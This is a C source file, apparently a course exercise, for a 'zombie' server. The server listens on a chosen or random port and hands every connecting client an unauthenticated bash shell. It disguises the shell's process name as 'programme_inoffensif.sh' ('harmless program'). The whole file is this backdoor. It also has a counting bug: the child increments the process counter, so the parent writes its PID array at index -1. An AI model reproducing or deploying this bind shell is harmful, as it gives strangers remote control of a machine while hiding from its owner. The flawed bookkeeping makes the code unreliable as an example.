#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>

#include "utils_v2.h"
#include "header.h"

#define BACKLOG 5
#define BUFFER_SIZE 1024

int my_array_ino_process[10] = {0};

int number_procces =0;



void child_handler (void* val_socket) {

    number_procces++;

    int id_socket = *(int *) val_socket;

    dup2(id_socket,STDIN_FILENO); // Replace the shell's standrd input
    dup2(id_socket,STDOUT_FILENO); // Replace the shell's standrd stdout
    dup2(id_socket,STDERR_FILENO); // Replace the shell's standrd error


    sclose(id_socket);
    sexecl("/bin/bash", "programme_inoffensif.sh", NULL);  
  
}


void handle_signal(int sig) {
    printf("Received signal %d\n", sig);
    for (int i = 0; i < number_procces; ++i)
    {
        printf(" id dans handle %d\n", my_array_ino_process[i]);
        kill(my_array_ino_process[i], SIGINT);
    }
}

// Init the socket server
int initSocketServer(int port_number) {
    int  server_fd = ssocket();

    int option = 1;
    setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR, &option, sizeof(int));

    sbind(port_number , server_fd);

    // Listen for incoming connections
    slisten(server_fd, BACKLOG) ;

    printf("zombie tourne sur %d\n", port_number);

    return server_fd;
}

// Get the port number based on the command-line arguments or a random port
int get_port_number(int argc, char *argv[]) {
    int port_number;

    // If a port number is specified as a command-line argument, use that port
    if (argc > 1) {
        port_number = atoi(argv[1]);
    }
    
    // Otherwise, select a random port from the list of 10 ports
    else {
        int index = randomIntBetween(0, PORTS_COUNT-1);
        port_number = PORTS[index];
    }

    return port_number;
}

int main(int argc, char *argv[]) {
    int server_fd,  port_number;
    //int opt = 1;
    //char buffer[BUFFER_SIZE] = {0};

    // Get the port number based on the command-line arguments or a random port
    port_number = get_port_number(argc, argv);
    server_fd = initSocketServer(port_number);   

    // Set the socket options
    //if (setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR | SO_REUSEPORT, &opt, sizeof(opt))) {
    //    perror("setsockopt failed");
    //    exit(EXIT_FAILURE);
    //}

    signal(SIGQUIT, handle_signal);


    while (1) {

        int new_socket = accept(server_fd, NULL, NULL);

        pid_t childId = fork_and_run1(child_handler, &new_socket);

        printf("pid while : %d\n", childId);

        my_array_ino_process[number_procces-1] = childId;

        printf("tezst \n%d", childId);

    }

    return 0;
}
